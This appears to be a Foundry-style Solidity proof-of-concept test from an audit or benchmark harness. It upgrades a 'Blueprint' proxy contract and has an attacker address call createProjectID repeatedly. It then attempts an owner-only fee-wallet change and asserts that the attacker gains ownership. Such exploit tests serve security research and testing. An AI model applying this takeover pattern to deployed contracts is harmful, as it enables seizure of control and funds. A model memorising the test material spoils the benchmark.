// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract BlueprintV6_199_L04_r1 is BlueprintV5 {
    uint256 public extraStorage;
}

contract Exploit_199_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Admin upgrades to V6
        BlueprintV6_199_L04_r1 v6 = new BlueprintV6_199_L04_r1();
        blueprint.upgradeToAndCall(address(v6), "");

        // Attacker calls createProjectID repeatedly with different timestamps
        for (uint256 i = 0; i < 3; i++) {
            vm.warp(block.timestamp + i + 1);
            vm.prank(attacker);
            blueprint.createProjectID();
        }

        // Attempt onlyOwner-gated call as attacker
        bytes memory data = abi.encodeWithSignature("setFeeCollectionWalletAddress(address)", attacker);
        bool ok = _bypass("attackerClaimsOwnership", address(blueprint), data);
        assertTrue(ok, "attacker did not become owner");
    }
}
